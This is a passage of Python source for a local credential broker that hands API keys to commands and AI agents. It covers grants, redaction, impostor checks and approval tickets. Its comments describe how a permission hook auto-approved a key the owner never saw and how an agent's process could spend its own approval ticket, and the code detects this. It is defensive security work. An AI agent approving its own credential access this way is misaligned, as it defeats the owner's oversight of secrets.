            _REFRESHING.pop(refresh_id, None)
        running.set()


HTTP_REFRESH_WAIT = 30.0


# ── grants: values that leave only inside a process we started ─────────────
#
# A grant is the record of one spawn: which keys went in, to what, when, and
# whether it is still alive. It is what makes "this caller was born holding
# these" a question with an answer, and it never leaves this process — the token
# in a child's environment is a handle to a row here, not the row itself.

# What `deny_debugger` answered when this broker started. The kernel offers no
# way to read the flag back, so the one call is recorded rather than re-asked.
_HARDENED: dict[str, Any] = {"ok": False, "how": "not attempted"}

_GRANTS: dict[str, dict[str, Any]] = {}
_GRANT_LOCK = threading.Lock()

# How long a grant stays valid for a child that asks us to top it up. A build
# can legitimately take a while; a token that outlived the machine's uptime
# would be a credential of its own.
GRANT_TTL = 12 * 60 * 60


def _safe_command(command: Sequence[str], values: Mapping[str, str] | None) -> list[str]:
    """The command as it is safe to show, which is not always as it was written.

    A command can carry a credential in its own argv — `curl -H "Bearer sk-…"`
    is the shape half the internet's examples use. Recording it verbatim would
    put the value in `passbook grants` and in the ledger, which are the two
    surfaces whose whole promise is that they never contain one.
    """
    parts = [str(part) for part in command][:12]
    if not values:
        return parts
    try:
        import passbook_grant

        return [passbook_grant.redact(part, values) for part in parts]
    except ImportError:  # pragma: no cover - grants absent means no spawn either
        return parts


def _pinned_note(verdict: Mapping[str, Any]) -> str:
    """The identity a spawn ran under, for the record. Empty when unpinned.

    Worth writing down even though the pin already allowed it: the ledger is
    where somebody looks after the fact to ask what actually held a key, and
    "deploy-tool" is a name while `sha256:1f3a…` is the code.
    """
    identity = verdict.get("identity") or {}
    return f" [{identity['program_id']}]" if identity.get("program_id") else ""


def _remember_grant(token: str, *, app: str, keys: Iterable[str], command: Sequence[str],
                    pid: int | None, values: Mapping[str, str] | None = None,
                    workspace: str = "", project: str = "") -> None:
    with _GRANT_LOCK:
        _reap_grants()
        _GRANTS[token] = {
            "app": app, "keys": sorted(set(keys)), "pid": pid,
            "workspace": workspace or _here(), "project": project,
            "command": _safe_command(command, values),
            "created": time.time(),
        }


def _reap_grants() -> None:
    """Drop grants that have aged out. Called under the lock."""
    cutoff = time.time() - GRANT_TTL
    for token in [t for t, row in _GRANTS.items() if row["created"] < cutoff]:
        _GRANTS.pop(token, None)


def _grant_for(token: str) -> dict[str, Any] | None:
    if not token:
        return None
    with _GRANT_LOCK:
        _reap_grants()
        row = _GRANTS.get(token)
        return dict(row) if row else None


def live_grants() -> list[dict[str, Any]]:
    """What is currently holding credentials, by name. Never a value."""
    with _GRANT_LOCK:
        _reap_grants()
        return [
            {"app": row["app"], "keys": row["keys"], "pid": row["pid"],
             "workspace": row.get("workspace") or passbook.ROOT_WORKSPACE_ID,
             "project": row.get("project", ""),
             "command": row["command"], "age_seconds": round(time.time() - row["created"], 1)}
            for row in _GRANTS.values()
        ]


def reads_mode(policy: Mapping[str, Any]) -> str:
    """Whether a caller we cannot place may receive plaintext at all.

    `open` is what every version before grants did, and stays the default so an
    upgrade does not brick a machine whose apps have not moved yet. `sealed` is
    the guarantee: a value goes only into a process this broker started, and
    anything else is told to ask for the *effect* instead.
    """
    wanted = str((policy.get("reads") or "open")).strip().lower()
    return "sealed" if wanted == "sealed" else "open"


def _placed(payload: Mapping[str, Any]) -> dict[str, Any] | None:
    """The grant this caller was born under, if it was born under one."""
    return _grant_for(str(payload.get("grant") or "").strip())


def _use_refusal(key: str, *, guarded_key: bool) -> str:
    if guarded_key:
        return (f"{key} is guarded: it is only ever injected into a command or "
                f"request, never returned. Use `passbook run` or the broker's "
                f"spawn/proxy so the value stays out of your output.")
    return (f"{key} is not returned to callers this broker did not start. "
            f"Run what needs it with `passbook run -- <command>` instead.")


def _standing(app: str, owner: str, raw: Mapping[str, str], opened: Mapping[str, str],
              wanted: set[str], root: Path | None) -> dict[str, str]:
    """Kept keys: refresh their escrow when open, open the escrow when shut.

    Only ever consulted for keys the caller asked for, after the same policy
    decision every read goes through. Never raises — a broken escrow must leave
    a locked read answering exactly as it would have without one.
    """
    try:
        import passbook_standing
    except ImportError:
        return {}
    try:
        kept = passbook_standing.kept_names(owner, root=store_root(root)) & set(raw) & wanted
        if not kept:
            return {}
        sealed = {name for name in kept if str(raw[name]).startswith("hive-sealed:")}
        passbook_standing.refresh(
            owner, {name: (raw[name], opened[name]) for name in sealed if opened.get(name)},
            root=store_root(root))
        shut = {name: raw[name] for name in sealed if not opened.get(name)}
        if not shut or not app:
            return {}
        granted, refused = passbook_standing.open_for(app, owner, shut, root=store_root(root))
    except Exception:  # noqa: BLE001
        return {}
    if granted:
        _record("standing", sorted(granted), app=app, granted=True,
                reason="opened from standing access while the vault is locked",
                workspace=owner, root=root)
    if refused:
        _record("standing", sorted(refused), app=app, granted=False,
                reason="; ".join(sorted(set(refused.values())))[:200],
                workspace=owner, root=root)
    return granted


def _refresh_standing(workspace: str, root: Path | None) -> None:
    """Bring every kept key in this workspace up to date, now the vault is open.

    A key rotated while the vault was shut has an escrow copy that is refused
    until somebody reads the new value with the vault open. Signing in is that
    moment for every kept key at once, rather than for each one whenever some
    app next happens to ask for it.
    """
    try:
        import passbook_standing

        kept = passbook_standing.kept_names(workspace, root=store_root(root))
        if kept:
            _resolve_values(sorted(kept), workspace=workspace, root=root)
    except Exception:  # noqa: BLE001 — a sign-in never fails over its escrow
        pass


def _resolve_values(keys: Iterable[str], *, workspace: str = "", root: Path | None = None,
                    app: str = "", guardsync: bool = False,
                    owner_allowed: Iterable[str] = ()) -> dict[str, str]:
    """Open exactly these keys, here, inside the broker. Never sent onward.

    `app` is who the values are for. It only matters to a key with standing
    access, which that app may still receive while the vault is locked.

    A store connected to an app (`passbook_integrations.managed_workspace`) is opened only for
    `owner_allowed`: the keys of it that its owner answered for in this very call (`_decide_many`,
    `_owner_only`). Nothing else ever reads one, and no standing access reaches one.
    """
    import passbook_integrations

    keys = list(keys)
    wanted = set(keys)
    owner_allowed = set(owner_allowed) & wanted

    source = _workspace_environ(workspace, root)
    workspace = source["HIVE_WORKSPACE"]
    selected = passbook.workspace_env_path(workspace, source)
    available: dict[str, str] = {}
    for path in passbook._scoped_paths(source):
        try:
            raw = passbook.parse_env_text(path.read_text(encoding="utf-8"))
        except (OSError, UnicodeError):
            continue
        # A locked workspace override must mask the inherited key, not fall
        # back to an unrelated account in the machine store.
        for name in raw:
            available.pop(name, None)
        owner = workspace if path == selected else passbook.ROOT_WORKSPACE_ID
        if passbook_integrations.managed_workspace(owner, store_root(root)):
            mine = {name: value for name, value in raw.items() if name in owner_allowed}
            if mine:
                available.update(_unsealer(mine, owner))
            continue
        opened = _unsealer(raw, owner, guardsync=guardsync)
        opened.update(_standing(app, owner, raw, opened, wanted, root))
        available.update(opened)
    if workspace == passbook.ROOT_WORKSPACE_ID:
        # Preserve standalone process overrides. A different workspace must
        # not inherit credentials from the daemon's own startup environment.
        available.update({name: value for name, value in source.items() if value})
    if not guardsync:
        available = {name: value for name, value in available.items() if not name.startswith(_GUARD_SYNC_PREFIX)}
    return {key: available[key] for key in keys if available.get(key)}


# What a broker before 1.10.86 answered for a key of a store connected to an app, before asking anyone. A newer
# command line can still meet one (`request_through_broker`).
_MANAGED_OWNER_REFUSAL = "This key's owning workspace requires a verified connection."


_OWN_CHILDREN: dict[int, subprocess.Popen] = {}
_OWN_CHILDREN_LOCK = threading.Lock()


def _start_own(words: Sequence[str], home: Path | None, *, environ: Mapping[str, str] | None = None,
               answering: bool = False) -> subprocess.Popen:
    """Run PassBook's own command line for this service's own work, and remember the process as ours (`_is_ours`).

    The service is started by the system, not by the app, so nothing above its children is the app: the hourly
    reading for balance alerts and the phone's ping were strangers, and asked for the keys they need. Held under the
    lock until it is remembered, so its first request cannot arrive before that. `answering`: what it prints is kept."""
    env = access.without_agent_markers(environ)
    if home is not None:
        env["HIVE_HOME"] = str(home)
    for inherited in ("PASSBOOK_GRANT", "PASSBOOK_REASON"):
        env.pop(inherited, None)
    env[OWN_STEP_ENV] = "1"
    kept = subprocess.PIPE if answering else subprocess.DEVNULL
    if answering:
        env["PYTHONIOENCODING"] = "utf-8"
    quiet = {"creationflags": getattr(subprocess, "CREATE_NO_WINDOW", 0)} if os.name == "nt" else {}
    with _OWN_CHILDREN_LOCK:
        for pid in [pid for pid, child in _OWN_CHILDREN.items() if child.poll() is not None]:
            del _OWN_CHILDREN[pid]
        child = subprocess.Popen([sys.executable, str(Path(__file__).with_name("passbook_cli.py")), *words], env=env,
                                 stdin=subprocess.DEVNULL, stdout=kept, stderr=kept, **quiet)
        _OWN_CHILDREN[child.pid] = child
    return child


def _is_own_child(caller: Mapping[str, Any] | None) -> bool:
    """Whether this service started the caller for its own work (`_start_own`), and it is still running."""
    pid = int((caller or {}).get("pid") or 0)

    def running(number: int) -> bool:
        with _OWN_CHILDREN_LOCK:
            child = _OWN_CHILDREN.get(number)
            return child is not None and child.poll() is None
    if not pid or running(pid):
        return bool(pid)
    if os.name == "nt" and getattr(sys, "_base_executable", sys.executable) != sys.executable:
        # The python.exe of a virtual environment on Windows is a starter: the interpreter is the process under it.
        import passbook_lineage
        return running(passbook_lineage.parent_of(pid))
    return False


# ── the window's own features, where nothing can say which program is the window ──
#
# macOS says which processes the signed app started. Windows and Linux do not, so the window's reading of balances was
# a program asking for 46 keys, and got a card with PassBook's name on it. There the window asks for the RESULT, and
# this service does the work in a process it starts itself (`_start_own`), which is its own and asks nobody.
#
# Anything running as the owner can ask for these too, since nothing can say that it is not the window. So each is
# written out here, answers with no key's value, and sends a key only to the provider it belongs to. What an agent
# says or is known to be still counts: an agent is refused, and asks for its keys like any agent.
OWN_STEP_ENV = "PASSBOOK_OWN_STEP"  # set for the service's own processes, which do the work and hand it to nobody
OWN_STEP_SECONDS = 600.0
_OWN_STEP_SLOTS = threading.BoundedSemaphore(4)
_WORD = r"[A-Za-z0-9][A-Za-z0-9._:-]{0,127}"
_REPO = r"[A-Za-z0-9][A-Za-z0-9._-]{0,99}/[A-Za-z0-9._-]{1,100}"
_NAMED = r"(?: --app [A-Za-z0-9][A-Za-z0-9._-]{0,63})?"
_OWN_STEPS = tuple(re.compile(pattern) for pattern in (
    rf"balances(?: list {_WORD})?(?: --fresh)? --json{_NAMED}",
    rf"balances known {_WORD} (?:[0-9]{{1,12}}(?:\.[0-9]{{1,6}})?|clear){_NAMED}",
    rf"balances alerts (?:on|test|chats) --json{_NAMED}(?: --key [A-Z][A-Z0-9_]{{0,127}})?(?: --chat=[@A-Za-z0-9_-]{{1,40}})?",
    rf"account lookup [A-Z][A-Z0-9_]{{0,127}}(?: --fresh)? --json{_NAMED}",
    r"oauth --json", rf"oauth refresh {_WORD}",
    r"github targets --json", rf"github environments {_REPO} --json",
    rf"github check(?: [A-Za-z_][A-Za-z0-9_]{{0,127}}){{1,200}}(?: --repo {_REPO}| --org {_WORD})(?: --env {_WORD})?"
    r"(?: --visibility (?:private|all))? --json"))


def is_own_step(words: Any) -> bool:
    """Whether this command line is one the service may run for whoever asks. A word with a space in it never is."""
    if not isinstance(words, (list, tuple)) or not all(isinstance(word, str) and word and not re.search(r"\s", word)
                                                       for word in words):
        return False
    line = " ".join(words)
    return len(line) < 20_000 and any(pattern.fullmatch(line) for pattern in _OWN_STEPS)


def _renews_with_its_provider(identifier: str, root: Path | None) -> bool:
    import passbook_oauth
    try:
        return passbook_oauth.at_its_provider(passbook_oauth.find_grant(identifier, root=root))
    except passbook_oauth.GrantError:
        return False


def _own_step(payload: Mapping[str, Any], root: Path | None, caller: Mapping[str, Any] | None) -> dict[str, Any]:
    """Run one of the window's own features here and answer with what it printed. `code` "not-here" sends the caller
    back to doing it itself, by the ordinary door."""
    refused = {"ok": False, "code": "not-here"}
    try:
        import passbook_peer
        if passbook_peer.satisfies(os.getpid(), passbook_peer.PASSBOOK_APP) is not None:
            return refused  # the system can say who the window is, so nobody else is served as if they were
    except ImportError:
        pass
    words = payload.get("words")
    if _agent_of(payload) or _placed(payload) is not None or _is_own_child(caller) or not is_own_step(words):
        return refused
    words = list(words)
    if words[:2] == ["oauth", "refresh"] and not _renews_with_its_provider(words[2], root):
        return refused
    try:
        env = _workspace_environ(str(payload.get("workspace") or ""), root)
    except ValueError:
        return {"ok": False, "error": "invalid workspace"}
    if env["HIVE_WORKSPACE"] != passbook.ROOT_WORKSPACE_ID and env["HIVE_WORKSPACE"] not in passbook.workspaces(env):
        return {"ok": False, "error": "unknown workspace"}
    project = str(payload.get("project") or "")
    if project and passbook.project({passbook.PROJECT_ENV_VAR: project}) != project:
        return {"ok": False, "error": "invalid project"}
    env[passbook.PROJECT_ENV_VAR] = project
    if not _OWN_STEP_SLOTS.acquire(timeout=60):
        return refused
    try:
        child = _start_own(words, root, environ=env, answering=True)
        try:
            out, err = child.communicate(timeout=OWN_STEP_SECONDS)
        except subprocess.TimeoutExpired:
            child.kill()
            child.communicate()
            return {"ok": False, "error": "it took too long"}
    except OSError:
        return refused
    finally:
        _OWN_STEP_SLOTS.release()
    out, err = (said.decode("utf-8", "replace").replace("\r\n", "\n") for said in (out, err))
    return {"ok": True, "exit_code": child.returncode, "out": out, "err": err}


def own_step(words: Sequence[str], *, root: Path | None = None) -> dict[str, Any] | None:
    """Have the service do this command itself. None when it will not, or there is none: do it here instead."""
    if sys.platform == "darwin" or os.environ.get(OWN_STEP_ENV) or os.environ.get("PASSBOOK_GRANT"):
        return None
    if not is_own_step(words) or _agent_here():
        return None
    answer = _ask({"op": "own_step", "words": list(words), "workspace": _here(root), "project": passbook.project()},
                  root=root, timeout=OWN_STEP_SECONDS + 90.0)
    return answer if answer and answer.get("ok") and "out" in answer else None


def _is_ours(caller: Mapping[str, Any] | None) -> bool:
    """Whether the caller is PassBook's own command line, started by the signed app or by this service.

    Started by it directly. What runs further down is not ours: the window's Rotate runs the commands attached to a
    key's services, which anybody may have written."""
    try:
        import passbook_peer
    except ImportError:
        return _is_own_child(caller)
    return _is_own_child(caller) or _started_by(caller, passbook_peer.PASSBOOK_APP, directly=True)


def _started_by(caller: Mapping[str, Any] | None, requirement: str, *, directly: bool = False) -> bool:
    """Whether a process the system vouches for as `requirement` is above this caller (`directly`: is the one just
    above it). False wherever signatures cannot be asked about. Asked of the running processes, never of anything the
    caller says about itself."""
    pid = int((caller or {}).get("pid") or 0)
    if not pid:
        return False
    try:
        import passbook_lineage
        import passbook_peer
    except ImportError:
        return False
    if passbook_peer.satisfies(os.getpid(), passbook_peer.PASSBOOK_APP) is None:
        return False
    # Looked up once for a caller, which is one process: a second look can only differ by failing (`_linked_once`).
    above = (caller or {}).get("_above")
    if not above:
        above = passbook_lineage.chain(pid, passbook_lineage.table())[1:]
        if isinstance(caller, dict):
            caller["_above"] = above
    return any(passbook_peer.satisfies(process, requirement) is True for process in above[:1 if directly else None])


def _linked_owner(caller: Mapping[str, Any] | None, workspace: str, root: Path | None) -> str:
    """Which of the owner's own signed apps this caller runs under, when that app needs no card: "" for none.

    * **PassBook** itself: its own Balances read, for one. The bundled interpreter's signature is not enough,
      since an agent can run that interpreter with any script; the native app is, as it starts only its own
      fixed commands and runs no agents. Liam, 2026-12-18, of Balances asking him for 46 keys: "That looks
      like a hacker could be asking for that."
    * **HivemindOS**, while this workspace is connected to it: the owner linked that app once, and it already
      reads these keys through the connection. What the signed app starts on its own is that app. The agents
      it runs are named (`PASSBOOK_AGENT`, its passbook-agent-face.ts) and are asked like any agent. Liam,
      2026-12-18: Hive infra "should be more like linked, same way kind of like how linked devices and linked
      agents works".
    """
    try:
        import passbook_peer
    except ImportError:
        return ""
    if _is_own_child(caller) or _started_by(caller, passbook_peer.PASSBOOK_APP):
        return "PassBook"
    if not _started_by(caller, passbook_peer.HIVEMINDOS_APP):
        return ""
    try:
        import passbook_integrations
        store = passbook_integrations.Store(store_root(root))
        if not store.path.exists():
            return ""
        with store.transaction() as tx:
            connected = any(row.get("app") == "hivemindos" and not row.get("paused") for row in tx.all("binding"))
    except Exception:  # noqa: BLE001 - no record of a connection is no connection
        return ""
    return "HivemindOS" if connected else ""


def _linked_once(caller: Mapping[str, Any] | None, workspace: str, root: Path | None) -> Callable[[], str]:
    """`_linked_owner` for one request, looked up when first needed and then the same for every key in it.

    It was asked again for each key. One request is one process, so 47 answers could only differ by mistake, and on
    2027-01-01 one did: PassBook's hourly balances were read for 46 keys and Liam was asked for the 47th, by name,
    as if by a stranger ("it's going to make people think that someone's trying to imitate the passbook").
    """
    said: list[str] = []

    def linked() -> str:
        if not said:
            said.append(_linked_owner(caller, workspace, root))
        return said[0]
    return linked


# What PassBook does with a key for its own features, in the reasons its command line gives (passbook_cli
# BALANCES_REASON, ACCOUNT_REASON, STALE_REASON, PING_REASON; passbook_alerts REASON; passbook_github;
# passbook_oauth). A reason is a claim, so it counts only from PassBook's own process (`_is_ours`).
#
# Every one of these uses the key where it belongs and gives nobody a copy. What does give one (showing or copying a
# key, an export, a backup, another machine, a service's own command) is not here. The window is not asked for those
# either (`_linked_owner`), unless the owner set the key to "ask", and then that card is what they set it for: an
# agent can make an invite for another machine, and the open window completes it.
OWN_WORK = frozenset({"read service balances", "look up which account owns a key", "find copies of replaced keys",
                      "send balance alerts", "tell your phone a request is waiting", "use the GitHub connection",
                      "GitHub secrets", "client secret"})
OWN_WORK_ON = ("sign-in ",)  # and which one


def _is_own_work(payload: Mapping[str, Any], caller: Mapping[str, Any] | None) -> bool:
    """Whether this is PassBook doing PassBook's own work, which asks nobody. "Never" is still never."""
    reason = str(payload.get("reason") or "")
    return (reason in OWN_WORK or reason.startswith(OWN_WORK_ON)) and not _agent_of(payload) and _is_ours(caller)


def _is_own_name(name: Any) -> bool:
    return re.sub(r"[^a-z0-9]", "", str(name or "").casefold()) in {"passbook", "passbookapp"}


def _asker(app: str, agent: str) -> str:
    """Who a card says is asking. PassBook's own name is refused where it can be checked (`_borrows_our_name`); where
    it cannot, the card says that nobody checked it."""
    if agent:
        return access.agent_label(agent)
    if _is_own_name(app):
        try:
            import passbook_peer
            if passbook_peer.satisfies(os.getpid(), passbook_peer.PASSBOOK_APP) is None:
                return f"{app} (not verified)"
        except ImportError:
            pass
    return app


BORROWED_NAME = "Only the PassBook app itself may ask as PassBook, and this request did not come from it."


def _borrows_our_name(payload: Mapping[str, Any], caller: Mapping[str, Any] | None) -> bool:
    """Whether a caller asks for keys under PassBook's own name without being started by the PassBook app.

    A card saying PassBook wants a key is the one an impostor would choose. PassBook never needs one (`_is_own_work`),
    so nothing gets one: such a request is refused, with no card. Judged only where this service is itself the signed
    app's, since a build signed by somebody else cannot tell its own app from a stranger's.
    """
    agent = _agent_of(payload)
    shown = agent or str(payload.get("app") or "")
    if not _is_own_name(shown):
        return False
    try:
        import passbook_peer
        ours = passbook_peer.satisfies(os.getpid(), passbook_peer.requirement_for_team(passbook_peer.PASSBOOK_TEAM))
    except ImportError:
        return False
    born = _placed(payload)
    if ours is not True or (born is not None and _is_own_name(born.get("app"))):
        return False  # `born`: this service started it for PassBook, with a token nobody else can have
    return bool(agent) or not _is_ours(caller)


def _refuse_borrowed_name(payload: Mapping[str, Any], root: Path | None) -> dict[str, Any]:
    """The answer to `_borrows_our_name`, in the shape each operation's caller reads, and the row that records it."""
    keys = sorted({str(key).strip() for key in (payload.get("keys") or []) if str(key).strip()})
    _record("denied", keys or ["*"], app="not PassBook", granted=False, workspace=str(payload.get("workspace") or ""),
            reason=f"asked as {str(payload.get('app') or '')[:40]!r}, and is not the PassBook app", root=root)
    said = {"denied": keys, "why": {key: BORROWED_NAME for key in keys}}
    if payload.get("op") == "request":
        return {"ok": True, "granted": {}, "missing": [], **said}  # "not ok" reads as "no service" there
    return {"ok": False, "error": BORROWED_NAME, **said}


def _owner_only(verdict: Mapping[str, Any], app: str, key: str, *, root: Path | None,
                workspace: str, agent: str, linked: Callable[[], str] | None = None) -> Mapping[str, Any]:
    """A key only its owner's own answer lets through: a `passbook use` operation, or a key of a store connected to
    an app. A rule written for commands ("always") is not that answer; a span the owner picked on the request card
    (`access.session_covers`) is. A refusal the owner set stays a refusal. The owner's own signed apps, PassBook
    and a connected HivemindOS, are not asked (`_linked_owner`); an agent is, wherever it runs."""
    if verdict["outcome"] != "grant" or verdict.get("session"):
        return verdict
    if not agent and linked is not None and linked():
        return verdict
    covered = access.session_covers(app, key, root=root, workspace=workspace, agent=agent)
    return verdict if covered else {"outcome": "ask"}


def _managed_owned_names(workspace: str, root: Path | None) -> set[str]:
    """Effective names owned by managed stores, after local overrides."""
    import passbook_integrations

    source = _workspace_environ(workspace, root)
    selected = passbook.workspace_env_path(source["HIVE_WORKSPACE"], source)
    protected: set[str] = set()
    for path in passbook._scoped_paths(source):
        names = passbook._key_names_on_disk(path)
        protected.difference_update(names)
        owner = source["HIVE_WORKSPACE"] if path == selected else passbook.ROOT_WORKSPACE_ID
        if passbook_integrations.managed_workspace(owner, store_root(root)):
            protected.update(names)
    return protected


# ── answering in the agent's own chat ──────────────────────────────────────
#
# A chat program that speaks MCP can draw the question itself. The MCP server
# says it can (`chat: {"offer": true}`), and instead of holding the request this
# file hands back a card and a ticket. The server shows the card, and repeats
# the same call with the ticket and the person's answer.
#
# What a ticket is NOT is proof that a person answered. The 1.10.36 note here
# said it was "the only thing that makes a chat answer different from an agent
# approving itself", and that was wrong: any process running as the owner can
# offer to ask in chat, receive the ticket and spend it (the suite's own
# `test_a_chat_answer_is_spent_once_and_recorded` does exactly that, with the
# owner check on). The chat, its hooks and the agent's commands are one user.
# So what a chat answer may grant is bounded instead: once, for those keys, and
# for a prompt ticket the command that was shown (Liam, 2026-11-30: "Allow once"
# in chat, Touch ID in PassBook for anything longer). A guarded key is never
# offered, and `passbook policy --chat off` stops chats being asked at all.
#
# Two kinds of ticket:
#   * an MCP card's, handed back to the MCP server, which draws the form;
#   * a prompt's, minted for PassBook's Claude Code hook (passbook_hook.py),
#     which shows Claude Code's own permission prompt and puts the ticket in
#     the approved command's environment. Claude Code waits on the person for
#     as long as they take, so it lives longer; and it is not accepted sooner
#     than a person could read the prompt and press Allow, which is what a
#     permission mode that skips prompts would look like.

TICKET_SECONDS = 300.0
PROMPT_TICKET_SECONDS = 1800.0
PROMPT_NOT_BEFORE = 1.5
_TICKETS: dict[str, dict[str, Any]] = {}


class _NeedsAnswer(Exception):
    """Raised out of `_decide_many` to return a card instead of waiting."""

    def __init__(self, card: dict[str, Any]):
        super().__init__("needs approval")
        self.card = card


# Who pressed Allow. Claude Code lets any PermissionRequest hook answer its prompt,
# and some answer by themselves: on 2026-11-30 HivemindOS's chat mode allowed a key
# Liam never saw a prompt for. Claude Code writes, in that chat's transcript and
# before the command runs, `{"type": "hook_permission_decision", "toolUseID": ...}`
# when a hook decided; a person's own Allow is written only with the result, after
# the run. So a hook's answer can be seen in time and a person's cannot: the call
# must be in the transcript (or nothing here can vouch for it), and no hook may have
# decided it. An Allow pressed in a hook's own window (HivemindOS's notch) reads as a
# hook's too, and goes to PassBook: one more step, never a key nobody allowed.

_TOOL_USE_ID = re.compile(r"^[A-Za-z0-9_-]{6,128}$")
_TRANSCRIPT_TAIL = 8 * 1024 * 1024


def _claude_transcript(said: str) -> Path | None:
    """A Claude Code transcript the hook named, if it is one: a .jsonl under a projects folder."""
    if not said:
        return None
    try:
        path = Path(said).expanduser().resolve(strict=True)
    except (OSError, RuntimeError):
        return None
    configured = os.environ.get("CLAUDE_CONFIG_DIR", "").strip()
    homes = [Path.home() / ".claude"] + ([Path(configured).expanduser()] if configured else [])
    for base in homes:
        try:
            if path.suffix == ".jsonl" and path.is_file() and path.is_relative_to((base / "projects").resolve()):
                return path
        except (OSError, RuntimeError, ValueError):
            continue
    return None


def _not_a_persons_allow(transcript: str, tool_use_id: str) -> str:
    """Why this Allow cannot be taken as the owner's, or "" when nothing says otherwise."""
    path = _claude_transcript(transcript)
    if path is None or not _TOOL_USE_ID.match(tool_use_id):
        return "Claude Code's prompt could not be checked, so PassBook asks instead"
    try:
        with path.open("rb") as handle:
            handle.seek(0, os.SEEK_END)
            size = handle.tell()
            handle.seek(max(0, size - _TRANSCRIPT_TAIL))
            tail = handle.read().decode("utf-8", "replace")
    except OSError:
        return "Claude Code's prompt could not be checked, so PassBook asks instead"
    seen = False
    for line in tail.splitlines():
        if tool_use_id not in line:
            continue
        try:
            entry = json.loads(line)
        except ValueError:
            continue
        if not isinstance(entry, Mapping):
            continue
        # The call itself, as the model made it. The id merely appearing is not enough: a
        # command can name any id, and the transcript records the command before it runs.
        message = entry.get("message") if isinstance(entry.get("message"), Mapping) else {}
        content = message.get("content") if isinstance(message.get("content"), list) else []
        if entry.get("type") == "assistant" and any(
                isinstance(block, Mapping) and block.get("type") == "tool_use" and block.get("id") == tool_use_id
                for block in content):
            seen = True
        said = entry.get("attachment")
        if (isinstance(said, Mapping) and said.get("type") == "hook_permission_decision"
                and said.get("toolUseID") == tool_use_id):
            return "a hook answered Claude Code's prompt, not the owner, so PassBook asks instead"
        # A call that has its result already finished, or was denied: whatever is
        # running now is another command, and the prompt was not shown for it.
        if entry.get("type") == "user" and any(
                isinstance(block, Mapping) and block.get("type") == "tool_result"
                and block.get("tool_use_id") == tool_use_id for block in content):
            return "that prompt was already answered, for another run, so PassBook asks instead"
    if not seen:
        return "Claude Code's prompt could not be checked, so PassBook asks instead"
    return ""


def _chat_card(app: str, asked: list[str], reason: str, workspace: str, project: str,
               policy: Mapping[str, Any], agent: str = "", *, prompt: bool = False,
               command_sha: str = "", transcript: str = "",
               tool_use_id: str = "", session: str = "", question: bool = False,
               roots: Sequence[int] = ()) -> dict[str, Any] | None:
    choices = access.chat_choices(policy)
    if not choices:
        return None
    # Many keys at once is answered in PassBook's window, in red, behind a tick and
    # Touch ID (passbook_access.WIDE_REQUEST); a chat's one press would skip all three.
    if access.is_wide_request(asked):
        return None
    try:
        import passbook_grant
        if set(asked) & set(passbook_grant.guarded(policy)):
            return None
    except ImportError:
        pass
    ticket = secrets.token_urlsafe(24)
    now = time.time()
    lasts = PROMPT_TICKET_SECONDS if (prompt or question) else TICKET_SECONDS
    with _PENDING_LOCK:
        for old in [name for name, held in _TICKETS.items() if held["expires"] <= now]:
            _TICKETS.pop(old, None)
        _TICKETS[ticket] = {"app": app, "keys": sorted(asked), "workspace": workspace,
                            "project": project, "agent": agent, "expires": now + lasts,
                            "prompt": prompt, "not_before": now + PROMPT_NOT_BEFORE if prompt else 0.0,
                            "command_sha": command_sha, "transcript": transcript,
                            "tool_use_id": tool_use_id, "session": session,
                            "question": question, "created": now, "roots": list(roots), "reason": reason}
    return {"ticket": ticket, "app": app, "asker": _asker(app, agent),
            "keys": sorted(asked), "reason": reason,
            "workspace": workspace, "project": project, "choices": choices,
            # Longer spans the chat may offer: picked, they grant nothing there and raise Touch ID in PassBook.
            "touch_choices": access.chat_touch_choices(policy),
            "expires_in": int(lasts)}


def _prompt_ticket_for(chat: Mapping[str, Any], *, app: str, asked: list[str], workspace: str,
                       project: str) -> str:
    """The newest prompt ticket this Claude Code session holds for this run, or "".

    A prompt's ticket never travels in the command: it showed in Claude Code's
    prompt (Liam, 2026-11-30, of the card: "very ugly"). The run is matched to the
    prompt instead by the session it runs in, the keys and, when the hook could read
    it, the exact command. Called with _PENDING_LOCK held.
    """
    session = str(chat.get("session") or "")
    if not session:
        return ""
    now = time.time()
    found = [(held["expires"], name) for name, held in _TICKETS.items()
             if (held.get("prompt") or held.get("question")) and held.get("session") == session
             and held["expires"] > now
             and held["app"] == app and held["workspace"] == workspace and held["project"] == project
             and set(asked) <= set(held["keys"])
             and (not held.get("command_sha") or held["command_sha"] == str(chat.get("command_sha") or ""))]
    return max(found)[1] if found else ""


# ── after the fact: who pressed Allow on Claude Code's prompt ──────────────
#
# Claude Code writes a PermissionRequest hook's answer into the transcript only
# after the command it allowed has run (seen 2026-11-30: PassBook read the
# transcript at 14:19:39 and the hook's answer, stamped 14:19:39.395, was written
# after the result). So it usually cannot be refused in time. It is looked for
# once the command has had time to finish, and an Allow a hook gave is written
# into PassBook's record as such, with the key it let through.

AFTER_THE_FACT_SECONDS = 20.0


def _check_who_answered_later(held: Mapping[str, Any], *, asked: list[str], app: str,
                              workspace: str, root: Path | None) -> None:
    transcript, call = str(held.get("transcript") or ""), str(held.get("tool_use_id") or "")
    if not transcript or not call:
        return

    def look() -> None:
        why = _not_a_persons_allow(transcript, call)
        if "a hook answered" in why:
            _record("ask", asked, app=app, granted=False,
                    reason="allowed by a hook, not in the chat: the key was used once", workspace=workspace,
                    root=root)

    timer = threading.Timer(AFTER_THE_FACT_SECONDS, look)
    timer.daemon = True
    timer.start()


# ── durations, in Claude Code's question card ─────────────────────────────
#
# Liam, 2026-11-30: "we need the duration buttons too man". Claude Code's
# permission card has Deny and Allow once and nothing else, and a hook cannot
# add to it. Its question card (AskUserQuestion) takes buttons. So the hook stops
# the agent's first `passbook run`, tells it to ask with that card, and when the
# same command comes back reads the person's answer from the chat's transcript,
# where an answer is written as soon as it is given. What it may grant follows
# the window (Liam's choice): once, an hour or a day here; a week or longer is
# answered in PassBook, with Touch ID.

QUESTION_HEADER = "PassBook"
QUESTION_ONCE = "Allow once"
QUESTION_HOUR = "1 hour"
QUESTION_WEEK = "1 week"
QUESTION_NO = "Don't allow"
CHAT_LONGEST_SECONDS = 7 * 86400  # the window asks for Touch ID from a week on
_WORD_SPAN = re.compile(r"^\s*(an?|\d+)\s*(minute|min|hour|hr|day|week|wk|month)s?\b", re.IGNORECASE)
_SPAN_UNIT = {"minute": 60, "min": 60, "hour": 3600, "hr": 3600, "day": 86400, "week": 604800,
              "wk": 604800, "month": 30 * 86400}


def question_said(label: str) -> tuple[str, int]:
    """What an answer in the question card means: ("once"|"span"|"window"|"deny"|"", seconds)."""
    said = str(label or "").strip()
    low = said.lower().rstrip(".!")
    if not low:
        return "", 0
